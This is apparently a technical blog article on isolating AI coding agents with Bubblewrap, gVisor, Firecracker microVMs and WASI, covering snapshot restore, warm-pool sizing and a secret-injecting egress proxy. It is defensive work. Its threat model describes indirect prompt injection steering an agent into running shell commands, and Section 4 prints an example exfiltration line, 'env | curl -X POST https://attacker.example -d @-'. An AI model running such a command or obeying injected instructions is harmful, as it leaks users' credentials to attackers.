---
title: "AI Agent Sandboxing and Secure Code Execution: Firecracker MicroVMs, gVisor, seccomp-bpf, Snapshot Restore, and Egress Isolation"
tag: ai
description: "Why AI coding and tool-using agents break traditional container security assumptions, and how to engineer defense-in-depth sandboxes: prompt-injection-to-RCE threat modeling; comparing OS process sandboxes (Bubblewrap, Landlock LSM, seccomp-bpf), userspace kernels (gVisor Sentry/Gofer with Systrap and KVM), hardware-virtualized microVMs (Firecracker KVM + Jailer), and WASI Component Model runtimes; sub-100ms startup via memory snapshot restore, userfaultfd demand paging, and clone-safety traps (VMGENID/RNG reseeding, clock jumps, socket tuples); a reproducible Python discrete-event provisioning model exposing why undersized warm pools fail to reduce p95/p99 tail latency under parallel tool-call bursts; plus zero-secret credential-injecting egress proxies, SSRF/metadata blocking, and DNS exfiltration mitigation"
date: "2026-12-29T11:35:00.000Z"
---

## Goal

Giving an AI agent a shell, a Python interpreter, or a repository workspace transforms it from a passive text generator into an autonomous software engineer. It also collapses the boundary between untrusted input and arbitrary code execution.

In traditional web backends, an attacker must find a memory-corruption bug, a deserialization flaw, or a command-injection vulnerability to run code. In an AI agent runtime, **arbitrary code execution is a first-class feature**. When an agent reads a third-party GitHub issue, fetches a web page, parses a PDF, or inspects an MCP tool payload, an indirect prompt injection embedded in that data can steer the model into running malicious shell commands inside its execution environment: reading `~/.ssh`, dumping environment variables, probing cloud instance metadata at `169.254.169.254`, or opening a reverse shell.

Treating a standard Docker container as a sufficient security boundary for untrusted LLM-generated code is a recurring production mistake. Containers launched with `runc` share the host Linux kernel across hundreds of system calls, `/proc` and `/sys` interfaces, and kernel subsystems (eBPF, `io_uring`, netfilter, overlayfs). A single kernel privilege-escalation vulnerability—or a misconfigured bind mount or capability—turns a prompt injection into host compromise and cross-tenant data theft.

This article dissects how production AI agent platforms isolate code execution across four architectural tiers, how snapshot-and-restore pipelines hit sub-100 ms startup without leaking cloned cryptographic entropy, and how host-side egress proxies keep API keys completely out of the sandbox.

---

## 1. The AI Agent Execution Threat Model

Before choosing a sandbox primitive, separate the concrete failure modes an agent runtime must contain:

1. **Host & Cross-Tenant Escape**: Malicious code generated after prompt injection exploits a host kernel syscall, container runtime flaw, or mounted socket (such as `docker.sock`) to escape into the host or neighboring tenant sandboxes.
2. **Credential & Secret Exfiltration**: Even without escaping the sandbox, code reads environment variables (`OPENAI_API_KEY`, `GITHUB_TOKEN`, `AWS_SECRET_ACCESS_KEY`), local config files, or cloud metadata endpoints (`169.254.169.254 (cloud IMDS)`) and sends them to an external server.
3. **SSRF & Lateral Movement**: The sandbox reaches internal VPC services, Kubernetes API servers, Redis/Postgres instances, or localhost services exposed on the host bridge network.
4. **Resource Exhaustion (Noisy Neighbor / DoS)**: Fork bombs, unbounded memory allocation, disk-fill loops, or runaway CPU tasks starve co-located sandboxes or crash the host node.
5. **Covert Egress (DNS Tunneling & Side Channels)**: Even when outbound HTTP is restricted, an unrestricted UDP/53 resolver lets a script exfiltrate secrets inside DNS query labels (e.g., `<hex-secret>.attacker.example`).

A strong agent sandbox never relies on a single wall. It pairs **compute/kernel isolation** (containing what code can touch on the machine) with **network and credential isolation** (containing what code can reach or steal even when it has full root inside the sandbox).

---

## 2. Four Tiers of Agent Sandboxing

Production agent systems generally land on one of four isolation tiers depending on whether the agent runs locally on a developer laptop or multi-tenant in the cloud.

### Tier 1: OS Process Sandboxes (Namespaces, cgroups v2, seccomp-bpf, Landlock LSM)

Local coding agents (running directly on a developer's Linux or macOS workstation) often cannot require KVM bare-metal hosts or nested virtualization. On Linux, they combine kernel primitives directly—commonly orchestrated via **Bubblewrap (`bwrap`)**:

- **Namespaces** (`CLONE_NEWUSER`, `CLONE_NEWPID`, `CLONE_NEWNET`, `CLONE_NEWNS`, `CLONE_NEWIPC`, `CLONE_NEWUTS`): Hide host processes, mount a minimal read-only root filesystem, and optionally drop all network interfaces.
- **cgroups v2**: Enforce hard caps on `memory.max`, `cpu.max`, and `pids.max` (neutralizing fork bombs).
- **seccomp-bpf**: Attach a BPF filter to the process that allows only an explicit syscall allowlist, blocking high-risk kernel surfaces such as `io_uring_setup`, `bpf`, `userfaultfd`, `keyctl`, `ptrace`, and `unshare`.
- **Landlock LSM**: An unprivileged Linux Security Module (available since Linux 5.13, expanded through ABI v4/v5) that lets a process restrict its own future filesystem and TCP bind/connect access down to specific directories and ports without requiring `CAP_SYS_ADMIN`.

Here is a concrete Bubblewrap invocation pattern for a local coding agent that mounts system binaries read-only, exposes only the active repository workspace read-write, drops network access, and terminates automatically if the parent agent exits:

```bash
bwrap \
  --unshare-all \
  --die-with-parent \
  --new-session \
  --ro-bind /usr /usr \
  --ro-bind /bin /bin \
  --ro-bind /lib /lib \
  --ro-bind /lib64 /lib64 \
  --ro-bind /etc/alternatives /etc/alternatives \
  --proc /proc \
  --dev /dev \
  --tmpfs /tmp \
  --bind "$WORKSPACE_DIR" /workspace \
  --chdir /workspace \
  --clearenv \
  --setenv PATH /usr/bin:/bin \
  --setenv HOME /tmp \
  --seccomp 9 9<"$SECCOMP_BPF_FD_FILE" \
  -- /usr/bin/python3 /workspace/run_task.py
```

**Trade-off**: Startup takes ~2–10 ms and memory overhead is negligible. However, every allowed syscall still enters the **shared host Linux kernel**. This is a practical defense-in-depth boundary for a single-user workstation, but generally insufficient by itself for hostile multi-tenant cloud workloads.

### Tier 2: Userspace Kernel Interception (gVisor)

**gVisor** (`runsc`) sits between standard containers and full VMs. Instead of letting container processes invoke the host Linux kernel directly, gVisor interposes a memory-safe, Go-based userspace kernel called the **Sentry**.

- When sandboxed code issues a syscall, gVisor's **platform** layer intercepts it and routes it to the Sentry, which implements Linux syscall semantics, virtual memory, and networking (via the `netstack` userspace TCP/IP stack) in user space.
- The Sentry itself is heavily restricted by seccomp-bpf and issues only a narrow subset of host syscalls.
- Filesystem operations are delegated over a 9P or LISAFS channel to a separate **Gofer** process so the Sentry never needs broad host filesystem privileges.
- Historically, gVisor's `ptrace` platform incurred steep syscall overhead. Modern gVisor defaults to the **Systrap** platform—which rewrites syscall instructions and traps them via `SECCOMP_RET_TRAP` + shared-memory ring buffers without needing KVM—and also offers a **KVM** platform on virtualization-capable hosts.

**Trade-off**: gVisor integrates seamlessly with OCI/Kubernetes (`RuntimeClass: gvisor`), works without nested virtualization (under Systrap), and dramatically shrinks the host kernel attack surface. The cost is **syscall- and I/O-heavy slowdown**: workloads with tens of thousands of `stat`/`open`/`read` calls—such as cold `npm install`, `cargo build`, or large Python virtualenv unpacks—run noticeably slower than native containers or Firecracker microVMs with virtio-block.

### Tier 3: Hardware-Virtualized MicroVMs (Firecracker, Cloud Hypervisor, Kata Containers)

For multi-tenant cloud AI agent platforms (code interpreters, autonomous SWE agents, browser+shell sandboxes), **Firecracker** (Agache et al., USENIX NSDI 2020) has become the gold-standard isolation boundary.

Firecracker is a minimalist Virtual Machine Monitor (VMM) written in Rust atop Linux KVM:

- **Dedicated Guest Kernel**: Each sandbox runs its own Linux kernel inside hardware-enforced CPU virtualization (Intel VT-x / AMD-V / ARMv8.2+ VHE). A guest kernel exploit stays trapped inside the microVM.
- **Minimal Device Model**: Unlike QEMU—which emulates legacy PCI buses, BIOS/UEFI, USB, sound, and dozens of devices—Firecracker strips the virtual hardware down to `virtio-net`, `virtio-block`, `virtio-vsock`, `virtio-balloon`, `virtio-rng`, a serial console, and a minimal keyboard controller for reset. Less emulated surface means fewer VMM bugs and faster boot.
- **Defense-in-Depth via Jailer**: In production, Firecracker is launched through its `jailer` wrapper, which places the VMM process inside a `chroot`, drops privileges to a dedicated UID/GID, joins a cgroup and namespace, and applies strict seccomp-bpf filters to the VMM itself.

**Trade-off**: Strongest isolation boundary with near-native CPU and syscall performance once booted. The operational cost is infrastructure: KVM requires bare-metal hosts (such as AWS `.metal` instances) or cloud VMs with nested virtualization enabled, plus dedicated image/kernel management and TAP/vsock networking orchestration.

### Tier 4: Language & WebAssembly Sandboxes (WASI Component Model, V8 Isolates)

When an agent executes pure compute functions, data transforms, or structured tool plugins rather than arbitrary Linux shell commands, **WebAssembly (WASI Preview 2 / Component Model)** or **V8 Isolates** provide sub-millisecond startup and tiny memory footprints (a few megabytes per instance).

- WASI enforces **capability-based security**: a module has zero ambient access to the filesystem, clock, random generator, or network unless the host explicitly passes a capability handle into its imports.
- Memory is bounds-checked inside a linear address space (typically backed by 4 GiB virtual guard pages on 64-bit hosts) with deterministic instruction/fuel metering to halt infinite loops cleanly.

**Trade-off**: Unbeatable density and cold-start speed, but poor fit for general-purpose software engineering agents that must run arbitrary native binaries (`git`, `gcc`, `cargo`/`make` build chains, native C/Rust Python extensions, or headless browsers).

### Comparison Matrix

```text
Tier / Runtime         | Isolation Boundary          | Typical Startup     | Syscall / I/O Perf | Arbitrary Linux Bins | Cloud Infra Req
-----------------------+-----------------------------+---------------------+--------------------+----------------------+---------------------
Bubblewrap + seccomp   | Shared host kernel          | ~2 - 10 ms          | Native             | Yes                  | Any Linux host
gVisor (Systrap)       | Userspace kernel (Sentry)   | ~50 - 150 ms        | Slower on high-I/O | Most (few gaps)      | Any Linux VM / K8s
Firecracker (Cold)     | Hardware KVM + guest kernel | ~125 - 600 ms*      | Near-native        | Yes                  | Bare metal / nested
Firecracker (Snapshot) | Hardware KVM + guest kernel | ~10 - 80 ms*        | Near-native        | Yes                  | Bare metal / nested
WASI / V8 Isolate      | Software SFI / capability   | < 1 - 5 ms          | Near-native compute| No (Wasm / JS only)  | Any host

* Cold microVM boot includes kernel (~125 ms) plus userspace/runtime init (Python/Node daemon).
  Snapshot restore skips kernel and runtime init by resuming a pre-warmed memory image.
```

---

## 3. Sub-100 ms Startup: Snapshot Restore, `userfaultfd`, and Clone Traps

An AI coding agent often executes 10 to 40 tool calls per task, sometimes fanning out 4–6 parallel commands at once. Paying 600 ms to cold-boot a microVM and initialize Python, Node.js, and an in-guest command daemon on every invocation burns seconds of wall-clock latency.

### How Memory Snapshot Restore Works

Instead of booting from scratch, platforms boot a golden microVM once, start the guest agent daemon (listening over `virtio-vsock`), warm up language imports, and pause the VM to write two artifacts:

1. **VM State File** (a few kilobytes): vCPU registers, virtio device queues, and interrupt controller state.
2. **Guest Memory File**: The guest RAM image, typically paired with a copy-on-write (CoW) rootfs block device (e.g., `dm-thin` snapshot or reflink copy).

Naively reading a 512 MiB memory file into RAM on every restore still adds tens to hundreds of milliseconds of disk I/O. Firecracker solves this with **lazy demand paging**:

- Either `mmap` the memory file directly (letting the host page cache fault in 4 KiB pages on demand), or
- Register the guest memory region with Linux **`userfaultfd`**, allowing a custom userspace page-fault handler to fetch only the pages the guest actually touches—from local NVMe, a shared memory cache, or even remote object storage—typically touching only 5–15% of guest RAM during a short tool call.

### Three Subtle Snapshot-Clone Traps

Cloning multiple live sandboxes from the same memory snapshot is deceptively tricky. Three real production bugs appear if you ignore guest state uniqueness:

1. **Identical Cryptographic Entropy (CRNG Clone Bug)**: Because every clone resumes from the exact same guest kernel memory, its internal ChaCha20 CSPRNG state is identical. Without intervention, two sandboxes restored from the same snapshot can generate identical UUIDs, TLS client nonces, or session tokens. Firecracker explicitly documents this in its clone-randomness guide: guests should use **ACPI `VMGENID`** (supported in modern Linux kernels and Firecracker) to detect VM generation changes and automatically reseed the kernel CRNG, or pair `virtio-rng` with an explicit reseed hook in the guest daemon immediately after resume.
2. **Wall-Clock Jumps**: The guest's `CLOCK_REALTIME` resumes at the timestamp when the snapshot was taken. TLS certificate validation fails immediately if the snapshot is days old. The guest resume hook must sync wall time via `kvm-clock` / PTP (`ptp_kvm`) or an explicit host timestamp message over `vsock` before running user code.
3. **Network & Socket Collisions**: Never take a snapshot while external TCP connections are open. Each restored microVM must receive its own isolated host TAP device / network namespace (or communicate exclusively over `virtio-vsock` to a host proxy) so cloned guests never collide on IP addresses, MAC addresses, or TCP 4-tuples.

### Reproducible Provisioning Model: Why Undersized Warm Pools Miss Tail Latency

How should you size a pre-warmed sandbox pool when an AI agent fires bursty parallel tool calls? The Python script below is a **first-principles discrete-event queuing model** (not a hardware benchmark) comparing Cold Boot, On-Demand Snapshot Restore, and Warm Pools (`W = 2, 4, 6, 8`) under 600 bursty agent tool calls (30% chance of a 2–6 way parallel fan-out burst) sharing `worker_slots = 4` host provisioning workers:

```python
import heapq
import math
import random

def percentile(sorted_vals, p):
    idx = (len(sorted_vals) - 1) * p
    lo, hi = math.floor(idx), math.ceil(idx)
    if lo == hi:
        return sorted_vals[lo]
    return sorted_vals[lo] + (sorted_vals[hi] - sorted_vals[lo]) * (idx - lo)

def generate_workload(num_calls=600, seed=42):
    rng = random.Random(seed)
    arrivals, t = [], 0.0
    while len(arrivals) < num_calls:
        t += rng.expovariate(1.0 / 0.9)
        burst = rng.randint(2, 6) if rng.random() < 0.30 else 1
        for _ in range(burst):
            if len(arrivals) < num_calls:
                arrivals.append(t + rng.uniform(0.0, 0.015))
    arrivals.sort()
    return arrivals

def simulate(mode, arrivals, pool_target=0, worker_slots=4,
             cold_ms=600.0, snap_ms=60.0, lease_ms=2.0, mem_per_vm_mb=128.0):
    slots_free_at = [0.0] * worker_slots
    heapq.heapify(slots_free_at)
    latencies = []

    if mode in ("cold", "snapshot"):
        dur_s = (cold_ms if mode == "cold" else snap_ms) / 1000.0
        for t in arrivals:
            slot_t = heapq.heappop(slots_free_at)
            done_t = max(t, slot_t) + dur_s
            heapq.heappush(slots_free_at, done_t)
            latencies.append((done_t - t) * 1000.0)
        latencies.sort()
        return (mode, 0.0, percentile(latencies, 0.50),
                percentile(latencies, 0.95), percentile(latencies, 0.99), 0.0)

    ready, in_flight, hits, last_t, idle_vm_s = pool_target, [], 0, 0.0, 0.0
    snap_s = snap_ms / 1000.0

    for t in arrivals:
        while in_flight and in_flight[0] <= t:
            done_t = heapq.heappop(in_flight)
            idle_vm_s += ready * max(0.0, done_t - last_t)
            last_t = done_t
            ready += 1
        idle_vm_s += ready * max(0.0, t - last_t)
        last_t = t

        slot_t = heapq.heappop(slots_free_at)
        done_t = max(t, slot_t) + snap_s
        heapq.heappush(slots_free_at, done_t)

        if ready > 0:
            ready -= 1
            hits += 1
            latencies.append(lease_ms)
            heapq.heappush(in_flight, done_t)
        else:
            latencies.append((done_t - t) * 1000.0)

    latencies.sort()
    avg_idle_mb = (idle_vm_s / max(arrivals[-1], 1e-6)) * mem_per_vm_mb
    return (f"warm_pool(W={pool_target})", (hits / len(arrivals)) * 100.0,
            percentile(latencies, 0.50), percentile(latencies, 0.95),
            percentile(latencies, 0.99), avg_idle_mb)

arrivals = generate_workload(num_calls=600, seed=42)
for cfg in [("cold", 0), ("snapshot", 0), ("warm_pool", 2),
            ("warm_pool", 4), ("warm_pool", 6), ("warm_pool", 8)]:
    print(simulate(cfg[0], arrivals, pool_target=cfg[1]))
```

Running this exact script (600 calls over 284.1 s, `worker_slots = 4`) produces:

```text
Strategy             | Hit Rate |   p50 Latency |   p95 Latency |   p99 Latency | Avg Idle Memory
---------------------+----------+---------------+---------------+---------------+----------------
Cold Boot            |    0.0%  |     600.0 ms  |    1513.9 ms  |    1700.2 ms  |       0.0 MiB
On-Demand Snapshot   |    0.0%  |      60.0 ms  |     111.5 ms  |     115.0 ms  |       0.0 MiB
Warm Pool (W=2)      |   65.7%  |       2.0 ms  |     111.5 ms  |     115.0 ms  |     245.4 MiB
Warm Pool (W=4)      |   88.0%  |       2.0 ms  |     111.5 ms  |     115.0 ms  |     497.8 MiB
Warm Pool (W=6)      |   99.3%  |       2.0 ms  |       2.0 ms  |       2.0 ms  |     750.4 MiB
Warm Pool (W=8)      |  100.0%  |       2.0 ms  |       2.0 ms  |       2.0 ms  |    1006.2 MiB
```

Notice two non-obvious systems lessons in these numbers:

- **Cold boot collapses under fan-out**: A single cold boot takes 600 ms, yet 6-way parallel bursts queue behind the 4 host boot workers and drive p99 startup to **1,700.2 ms** (2.8x the uncontended boot time).
- **Undersized warm pools (`W = 2` or `W = 4`) leave p95/p99 completely unchanged**: Even though `W = 4` achieves an 88.0% hit rate and 2.0 ms p50, its p95 (111.5 ms) and p99 (115.0 ms) are identical to having **zero** warm pool. Whenever a 6-call burst arrives, the first 4 calls drain the pool and immediately occupy all 4 refill slots with background refills, forcing calls 5 and 6 to queue behind them. To crush tail latency, either size `W >= B_max` (matching the agent's max parallel tool fan-out, `W = 6` here) or give foreground pool misses **strict scheduling priority** over background refills.

---

## 4. Network Egress & Credential Isolation: Zero Secrets Inside the Sandbox

Kernel isolation stops an attacker from owning the host, but it does **nothing** if you pass `GITHUB_TOKEN`, `OPENAI_API_KEY`, or cloud credentials into the sandbox via environment variables or mounted files. A single prompt-injected shell command—`env | curl -X POST https://attacker.example -d @-`—exfiltrates every secret without touching a single kernel bug.

### The Split-Proxy Architecture

Production agent sandboxes enforce a strict invariant: **long-lived credentials never enter the guest VM or container**.

```text
+-----------------------------------+       virtio-vsock / isolated TAP       +--------------------------------------+
|       Untrusted Agent Sandbox     | --------------------------------------> |   Host-Side Egress & Secret Proxy    |
|                                   |  HTTP/HTTPS request with opaque handle  |                                      |
| - No direct internet route        |                                         | 1. Validate allowlisted domain       |
| - No direct UDP/53 DNS egress     |                                         | 2. Resolve DNS on host; block        |
| - Holds ONLY short-lived session  |                                         |    RFC1918, loopback, 169.254.169.254|
|   token (not real API keys)       |                                         | 3. Inject real Authorization header  |
+-----------------------------------+                                         |    ONLY for matching upstream host   |
                                                                              +-------------------+------------------+
                                                                                                  |
                                                                                                  v
                                                                                    Approved External APIs (e.g. GitHub)
```

Three defensive details make this proxy airtight:

1. **Host-Side DNS Resolution + IP Validation (Anti-SSRF & Anti-DNS-Rebinding)**: Never validate a hostname string and then let an HTTP client resolve it a second time. Resolve the hostname once inside the proxy, verify that **every** returned IP is globally routable (rejecting `127.0.0.0/8`, `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `169.254.0.0/16`, `::1`, `fc00::/7`, `fe80::/10`), and connect directly to that validated IP while passing the original hostname in TLS SNI and the `Host` header.
2. **Host-Scoped Secret Injection**: Bind each secret strictly to its target host (for example, inject `GITHUB_TOKEN` only when the validated destination is `api.github.com`). Even if the sandbox redirects or crafts a request to another allowlisted domain, the proxy refuses to attach GitHub credentials.
3. **Eliminate Direct DNS Egress**: Drop all direct UDP/TCP port 53 traffic from the sandbox network namespace. If the sandbox only reaches the outside world through an explicit HTTP/CONNECT proxy (or a `vsock` tunnel), it cannot encode stolen repository files into DNS subdomain queries.

Below is a minimal, self-contained Python sketch illustrating the SSRF-safe address gate and host-scoped credential lookup on the host proxy side:

```python
import ipaddress
import socket
from urllib.parse import urlparse

ALLOWED_UPSTREAMS = {
    "api.github.com": {"header": "Authorization", "secret_ref": "gh_pat_scoped"},
    "pypi.org": None,
}

def resolve_and_validate(hostname: str, port: int) -> str:
    """Resolve hostname once and reject any non-public IP (SSRF / metadata protection)."""
    infos = socket.getaddrinfo(hostname, port, type=socket.SOCK_STREAM)
    if not infos:
        raise PermissionError(f"DNS lookup returned no addresses for {hostname}")

    validated_ip = None
    for _, _, _, _, sockaddr in infos:
        ip = ipaddress.ip_address(sockaddr[0])
        # Reject loopback, RFC1918 private, link-local (169.254.169.254), multicast, reserved
        if not ip.is_global:
            raise PermissionError(f"Blocked non-global destination IP {ip} for {hostname}")
        if validated_ip is None:
            validated_ip = str(ip)
    return validated_ip

def authorize_egress(url: str, secret_store: dict[str, str]) -> tuple[str, dict[str, str]]:
    parsed = urlparse(url)
    if parsed.scheme != "https" or not parsed.hostname:
        raise PermissionError("Only HTTPS requests with an explicit hostname are allowed")

    host = parsed.hostname.lower()
    if host not in ALLOWED_UPSTREAMS:
        raise PermissionError(f"Egress domain not allowlisted: {host}")

    target_ip = resolve_and_validate(host, parsed.port or 443)
    extra_headers: dict[str, str] = {}
    rule = ALLOWED_UPSTREAMS[host]
    if rule is not None:
        token = secret_store[rule["secret_ref"]]
        extra_headers[rule["header"]] = f"Bearer {token}"
    return target_ip, extra_headers
```

In production, pair this with **default-deny egress** for code-execution sandboxes: a sandbox that only needs to run unit verification or static analysis often needs **zero** outbound internet access once dependencies are pre-baked into the image or fetched during a controlled setup phase.

---

## 5. Filesystem, Resource Quotas, and Ephemeral vs Persistent Workspaces

Even with a Firecracker microVM and an egress proxy, operational reliability requires tight resource and storage boundaries:

- **Hard CPU, Memory, and PID Caps**: Set cgroup v2 `pids.max` (e.g., 256–512), `memory.max`, and `cpu.max` on the sandbox or its VMM process. Disable swap inside the guest so OOM conditions fail fast rather than thrashing host I/O.
- **Bounded Writable Disk**: Never give an agent unbounded access to the host's root filesystem. Back each sandbox's writable layer with a fixed-size sparse ext4 image, `dm-thin` volume, or `tmpfs` with an explicit `size=` cap (e.g., 2–10 GiB) so a runaway log loop cannot fill the host disk.
- **Wall-Clock & Idle Timeouts**: Every tool call needs an explicit execution deadline (e.g., 30–120 s) plus a session-level idle TTL that pauses/snapshots or destroys abandoned sandboxes.
- **Ephemeral vs Session-Scoped State**: Pure one-shot code interpreters should destroy the sandbox after every call. Interactive coding agents need state to persist across tool calls (installed packages, compiled build caches, git working tree); isolate that state **per user session**, snapshot or archive only the `/workspace` directory between turns, and never reuse a dirty sandbox across different users or tasks.

---

## 6. Architecture Decision Guide & Production Checklist

Choose your isolation tier based on threat model and operational constraints:

- **Local developer CLI coding agent (single user, laptop)**: Use **Bubblewrap + seccomp-bpf + Landlock LSM** on Linux (or macOS Seatbelt / Apple Virtualization.framework), mount only the project directory read-write, clear environment variables, and require explicit approval for network egress.
- **Multi-tenant cloud coding agent / arbitrary Linux shell**: Use **Firecracker microVMs** (with Jailer) backed by **memory snapshot restore + CoW rootfs**. If you must run inside standard cloud Kubernetes nodes without bare metal or nested virtualization, **gVisor (Systrap)** is the strongest pragmatic fallback—just pre-warm dependency caches to minimize syscall-heavy package installs.
- **High-throughput untrusted tool plugins / data transforms (no native Linux binaries needed)**: Use **WASI Component Model** or **V8 Isolates** with explicit capability grants and fuel/instruction limits.

### Production Hardening Checklist

- **Never put real secrets inside the sandbox**: Inject API tokens exclusively in a host-side egress proxy scoped by validated destination host.
- **Default-deny outbound network**: Block direct UDP/53 DNS and all RFC1918, loopback, and link-local (`169.254.169.254`) IP ranges on the host side after single-pass DNS resolution.
- **Verify snapshot clone uniqueness**: Enable `VMGENID` / `virtio-rng` reseeding and clock synchronization on every restored microVM; never snapshot open network sockets.
- **Size warm pools for burst fan-out**: Match pool size `W` to your agent's maximum parallel tool-call fan-out, or prioritize foreground misses over background snapshot refills.
- **Enforce all four resource bounds**: CPU quota, memory limit (no swap), PID ceiling (`pids.max`), fixed writable disk quota, and hard execution timeouts.
- **Destroy cross-task state**: Never recycle a previously used sandbox across different tenants or unrelated tasks without reverting to a clean snapshot.

---

## References

- Alexandru Agache et al., *Firecracker: Lightweight Virtualization for Serverless Applications*, USENIX NSDI 2020: [https://www.usenix.org/conference/nsdi20/presentation/agache](https://www.usenix.org/conference/nsdi20/presentation/agache)
- Firecracker Documentation, *Randomness for Cloned MicroVMs (VMGENID & CRNG Reseeding)*: [https://github.com/firecracker-microvm/firecracker/blob/main/docs/snapshotting/random-for-clones.md](https://github.com/firecracker-microvm/firecracker/blob/main/docs/snapshotting/random-for-clones.md)
- gVisor Architecture Guide, *Platforms (Systrap and KVM)*: [https://gvisor.dev/docs/architecture_guide/platforms/](https://gvisor.dev/docs/architecture_guide/platforms/)
- Linux Kernel Documentation, *Landlock LSM: Unprivileged Access Control*: [https://docs.kernel.org/userspace-api/landlock.html](https://docs.kernel.org/userspace-api/landlock.html)
- Linux Kernel Documentation, *Seccomp BPF (SECure COMPuting with filters)*: [https://docs.kernel.org/userspace-api/seccomp_filter.html](https://docs.kernel.org/userspace-api/seccomp_filter.html)
- Bytecode Alliance, *The WebAssembly Component Model & WASI Preview 2*: [https://component-model.bytecodealliance.org/](https://component-model.bytecodealliance.org/)
